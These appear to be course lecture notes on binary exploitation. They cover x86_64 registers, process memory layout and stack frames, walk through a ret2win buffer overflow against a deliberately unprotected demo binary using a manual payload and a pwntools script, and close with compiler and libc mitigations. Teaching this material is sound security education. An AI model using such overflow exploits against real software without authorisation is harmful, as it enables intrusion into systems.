# Lecture 10 - Binary Exploitation

## Lecture notes

### Important concepts

__RIP__ (Return Instruction pointer)
- Points to the next instructions the CPU will execute.

__RBP__ (Base Pointer)
- Marks the base of the current stack frame (used for accessing function variables)

__RSP__ (Stack Pointer)
- Points to the top of the stack (where the data is pushed/popped).

__please not that on linux stack grows down-wards__


### Different register categories

__Special-purpose registers__
- RIP (Control flow), RSP (Stack management), RBP (stack frame reference).
__General-purpose registers__ 
- Used for arithmetic, data movement,...
__Calling conventions__
- Some registers are used for passing function arguments (RDI, RSI,...)

### OS and Architecture differences
- Same architecture (for example x86_64) will use same registers regardless of OS.
- Different Operating Systems might follow different calling conventions.
- Linux/macOS uses RDI, RSI, RDX, RCX, R8, R9 for arguments.
- Windows uses RCX, RDX, R8, R9 for arguments.
- System call mechanisms might differ for example Linux uses specific registers while Windows has internal APIs.
most of the times the bugs that happen on x86_64 doesnt mean its the same on another operating system but it can happen(low chance).

### Memory layout
Process memory, high to low addresses (Linux):
- __Stack__ - call frames, local variables, return addresses, saved registers. Grows down.
- __Heap__ - dynamic allocation (malloc/new). Grows up, freed manually.
- __BSS__ - uninitialized globals/statics, zeroed at runtime.
- __Data__ - initialized globals/statics, read/write.
- __Text__ - the code itself, usually read-only, lowest addresses.

### The stack frame
- A function's frame holds: return address, saved RBP, local variables, saved registers.
- On return, the saved return address is popped into RIP and execution continues there.
- That saved return address is exactly what a buffer overflow overwrites.

### IMPORTANT
- Instruction pointer (RIP/EIP) determines where program goes next.
- When writing function address, we change order of the
numbers and split them into parts with \x.
- Example: address 0x0000123456 becomes \x56\x34\x12\x00\x00

### Buffer overflow basics
- As we saw in previous image we apply special compiler flags.
- Important take a way is that we did this to make this attack showcase possible without making it extremely complicated.
- Technique we are about to demonstrate is called ret2win (return to win) which is really common in CTFs

### Ret2Win

- Ret2Win is one of the most well known and simple techniques.
- It overwrites the address that program is supposed to go to next and changes it to another function’s address.
- In CTFs and our example we will do it just to print the flag.
- In real-world attackers can combine this technique with ROP (Return-oriented programming) to gain code execution

### Finding the offset
- Character 'A' = 0x41 in hex, easy to spot in a crashed address.
- Feed 31*A, crash, check if the faulting address ends in 41 -> one byte into RIP.
- Confirm with 32*A -> last four digits are 4141.
- Or calculate it from input size + alignment + architecture (see Additional research).

### Crafting the exploit (ret2win demo)
Goal: call reachMe(), which is never called normally.
- reachMe address -> 0x401156
- Offset to reach RIP -> 40
- Payload = A * 40 + address of reachMe (written little-endian)
- Result: program prints "binExp - function reached!" = success.

Manual payload:
```python
reachMe = "\x56\x11\x40\x00\x00\x00\x00\x00"
offset = 40
print(chr(0x41) * offset + reachMe)
```

Note: the fixed address `\x56\x11\x40...` only works because the binary is compiled `-no-pie` (fixed load address). With PIE on, the address would change every run.

### Pwntools exploit
Same exploit, cleaner:
```python
from pwn import *

elf = ELF("./program")
reachMe = elf.symbols["reachMe"]
print(f"ReachMe address = {hex(reachMe)}")

inputSize = 32
offset = inputSize + 8        # 32 buffer + 8 saved RBP = 40
payload = b"A" * offset
payload += p64(reachMe)       # handles little-endian for you

p = process("./program")
p.send(payload)
p.shutdown()
out = p.recvall(timeout=1)
print(out.decode(errors="ignore"))
```

### Mitigations - compilers & libc
- Demo binary compiled with protections off on purpose: -fno-stack-protector -no-pie -g
- Modern compilers warn on unsafe reads (e.g. read into an undersized buffer triggers -Wstringop-overflow). Use -Wall / -Wextra for more.
- gets was removed from newer glibc (unsafe); fgets is the safe alternative.
- Many functions gained _s variants (e.g. strcpy_s) that do bounds checks automatically.

## Tools & Commands

| Tool | Command | Purpose |
|---|---|---|
| Objdump | `objdump -d ./program` | Examine the assembly code of a given binary. |
| Objdump + grep | `objdump -d program \| grep ">:"` | List only function names and addresses (how we found `reachMe`). |
| ROPGadget | `ROPGadget --binary ./program` | Extract all `ret` gadgets from the program (useful for the lab). |
| Pwntools | `from pwn import *` | Python library for writing exploits; handles address conversion, sending payloads, reading output. |
| Checksec | `checksec --file=./program` | Check what protections the binary uses (NX, PIE, canary, RELRO). |
| GDB | `gdb ./program` | GNU Debugger — step through the program and inspect the stack/crashes. |

## Additional research
- Why is 40 the offset? Could it be calculated knowing the buffer size was 32?
- fflush function and the impact of \n on functions that print.
- Sending a payload over the network using pwntools.

## Online Resources
- [Pwntools documentation](https://docs.pwntools.com/en/stable/)
- [GDB intro document](https://beej.us/guide/bggdb/)